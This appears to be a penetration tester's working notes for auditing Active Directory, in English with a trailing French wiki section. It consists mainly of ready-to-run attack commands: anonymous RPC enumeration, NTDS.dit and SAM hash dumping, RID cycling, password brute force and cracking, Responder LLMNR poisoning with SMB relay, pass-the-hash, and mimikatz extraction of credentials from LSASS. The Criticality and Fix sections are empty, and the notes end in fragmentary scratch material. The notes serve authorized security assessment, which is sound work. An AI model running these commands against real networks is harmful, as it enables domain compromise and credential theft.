# Test the Active Directory hardening

## Scope
Checks include:
* Password policy
* Anonymous access
* SMB signing
* Secrets in GPO
* LAPS usage
* Current functional level
* ...

## Assessment
### Identify the Domain controller
Most of the time, the Domain controller is also the DHCP and the DNS.  
The Domain controller should respond at a DNS/NETBIOS/LLMNR query on the raw domain name. This domain name can be gathered using port 445 of the Windows machines in the network:
```
$ nbtscan 192.168.0.0/24  
# nmap -p 445 -sV -sC -n <IP>  
$ host mydomain.lan  
```
Also, consider a machine with ports 88 and/or 139 opened to probably be a domain controller.

### Test for anonymous access
```
$ rpcclient -U "%" (-W <DOMAINANME>) <IP>
> enumdomusers                 // list user accounts
> enumdomgroups                // list groups
> queryusergroups <USERRID>    // get user's groups
> querygroupmem 0x200          // get members of the admin group
> querydominfo                 // general information about the domain
> querydispinfo                // description of the users of the domain (SOMETIMES PASSWORD CAN BE FOUND)
> queryuser <USERRID>          // get user info
> querygroup <GROUPRID>        // get groupinfo
> getdompwinfo                 // get domaine password policy
```
### Dump domain information
#### Using LDAP
The tool ldapdomaindump permits to extract all the useful information in csv, html and json formats:
```
python2 ldapdomaindump.py -u <domain>\\<user> -p <passwd> ldap://<ip_DC>:389
```
#### Using NTDS.dit
NTDS.dit is a file designed to domain controller replication. It contains all the internal configuration and can be parsed.  
To create this file you need an administrator/SYSTEM access to domaine controller and a powershell:
```
C:\>ntdsutil
ntdsutil: activate instance ntds
ntdsutil: ifm
ifm: create full c:\pentest
ifm: quit
ntdsutil: quit
``` 

### Test for permissive ACL on named pipes
https://hackinparis.com/data/slides/2017/2017_Cohen_Gil_The_forgotten_interface_Windows_named_pipes.pdf

### Test for SMB signing
Two possible dedicated tools are:
```
python RunFinger.py -i <IP_RANGE> > outputfile.txt
crackmapexec smb --gen-relay-list <IP_RANGE> > outputfile.txt
```

### Test for security issues due to low functional level
Old functional levels (like Windows Server 2003) use LM hashes to store password which is very unsecure and reversible.  
From a host hard drive, check if there is LM non empty hashes. Two useful tools are:
```
./pwdump.py <system hive> <SAM hive>   // if you run from a Live OS
msf> hashdump                          // if you run from a meterpreter session
```
An empty LM hash looks like:
```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:...
```

### Test for enabled local administrator
Since the machine is included in a domain, the local machine administrator should be disabled or different in every host (using LAPS).
From a host hard drive, check if the administrator password is empty. Two useful tools are:
```
./pwdump.py <system hive> <SAM hive>   // if you run from a Live OS
msf> hashdump                          // if you run from a meterpreter session
```
An empty hash looks (LM and NTLM) like:
```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
```

## Loot and pivoting  
### RID cycling attack
Without the actual name of the users, you can try bruteforce based on RID guessing (https://github.com/trustedsec/ridenum)  
```
ridenum.py 192.168.1.50 500 50000
```

### Dictionary or Bruteforce attack
If the password policy does not set an attempt limitation, you can make a online bruteforce against the whole users' list on the Domain controler.  
Useful tools are:
```
msf > use auxiliary/scanner/smb/smb_login
patator
``` 
If you get a hashdump from LLMNR poisoning, meterpreter hashdump, etc. you can perform an offline attack. LM hashes are easier to break.
```
john <HASHDUMP_FILE> --format=nt-old                     // for LM hashes
john <HASHDUMP_FILE> --format=nt (--wordlist=$WORDLIST)  // for NT hashes
```

### NetBios and LLMNR poisoning
If SMB signing is not mandatory, you can intercept user account authentication attempt:
```
responder -I eth0 -v     // do a NetBios LLMNR poisoning and grab the challenge response hashes
```
Responder can also be configured to redirect user authentication. In `responder.conf`, set `SMB`,`HTTP` and `HTTPS` to `OFF` in the list of servers to start, then:
```
python MultiRelay.py -t <TARGET_IP> -u ALL
responder -I eth0 -v                         // run it in another shell
```

### Admin credentials grabbed
Localize host where the credentials are valid:
```
crackmapexec -u <USERNAME> -p <PASSWORD> --shares <IP_RANGE>     
crackmapexec -u <USERNAME> -H <(NT)LM_HASH> --shares <IP_RANGE>  // for pass-the-hash technique
```

From a remote admin access, quick win are:
* extract other passwords from the LSASS process using `mimikatz`  
`crackmapexec -u <USERNAME> -p <PASSWORD> <IP_RANGE> -M mimikatz`
* extract saved passwords using `laZagne`
* extract local hashes with `metasploit` hashdump` or 



## Criticality


## Fix


## Resources
https://bitvijays.github.io/LFF-IPS-P3-Exploitation.html  
https://pen-testing.sans.org/blog/2013/04/25/smb-relay-demystified-and-ntlmv2-pwnage-with-python  
https://byt3bl33d3r.github.io/practical-guide-to-ntlm-relaying-in-2017-aka-getting-a-foothold-in-under-5-minutes.html  





   
=== 4.3) Connection au DC, récupération de la base sam : ===
  * logger la session metasploit pour avoir les sortie quelques part : <code>metasploit> spool $fichier_log</code>
  * utiliser psexec puis samdump 
  * casser les hash :
<code>
//hash LM (première partie du hash non vide : différente de aad3b435b51404eeaad3b435b51404ee)

</code>

   


==== 5) Récup d'info pour rapport : ====
  * Utiliser Ping Castle 
<code>
// depuis une vm windows connecté au réseau 
pingcastle.exe --healthcheck --server $IP_DC --user $USER --password $PASSWORD --advanced-live --nullsession
</code>

----

====== EN VRAC ======

==== Recup d'infos ====



** Tester le SYSVOL **\\
https://adsecurity.org/?p=2288\\



** Se connecter avec un comtpe du domaine **
<code> rpcclient -U user%password -W <domain> <ip> </code>





named pipe:
  * https://hackinparis.com/data/slides/2017/2017_Cohen_Gil_The_forgotten_interface_Windows_named_pipes.pdf

----

====== TOOLS ======
==== Importer ntds.dit ====

</code>

dump de password hash avec ntdsextract et libesedb:
<code>
esedbexport -m tables path/to/ntds.dit
python dsusers.py ~/ntds.export/datatable.3  ~/ntds.export/link_table.4 ~/TEMP  --passwordhashes --passwordhistory --lmoutfile LM.out --ntoutfile NT.out --pwdformat john --syshive ~/SYSTEM
</code>
==== BTA ====
[[https://bitbucket.org/iwseclabs/bta/src|Lien BTA bitbucket]]

Pour l'installtion : 
  * pip install bta
  * mongodb (apt-get install mongodb-server)
  * python headers (apt-get install python-dev)
  * libesedb ([[https://pypi.python.org/pypi/libesedb-python/20170121|libesedb 2017]]):
<code>
./configure --enable-python
make
sudo make install
sudo ldconfig
</code>

Utilisation :
<code>
sudo service mongodb start
btaimport -t ReST -C ::mabase /lien/vers/ntds.dit -h
btaimport -t ReST -C ::mabase /lien/vers/ntds.dit info
btaimport -t ReST -C ::mabase /lien/vers/ntds.dit CheckUAC accountDisable
</code>

==== PingCastle ====

==== Icebreaker ====

https://github.com/DanMcInerney/icebreaker/blob/master/README.md


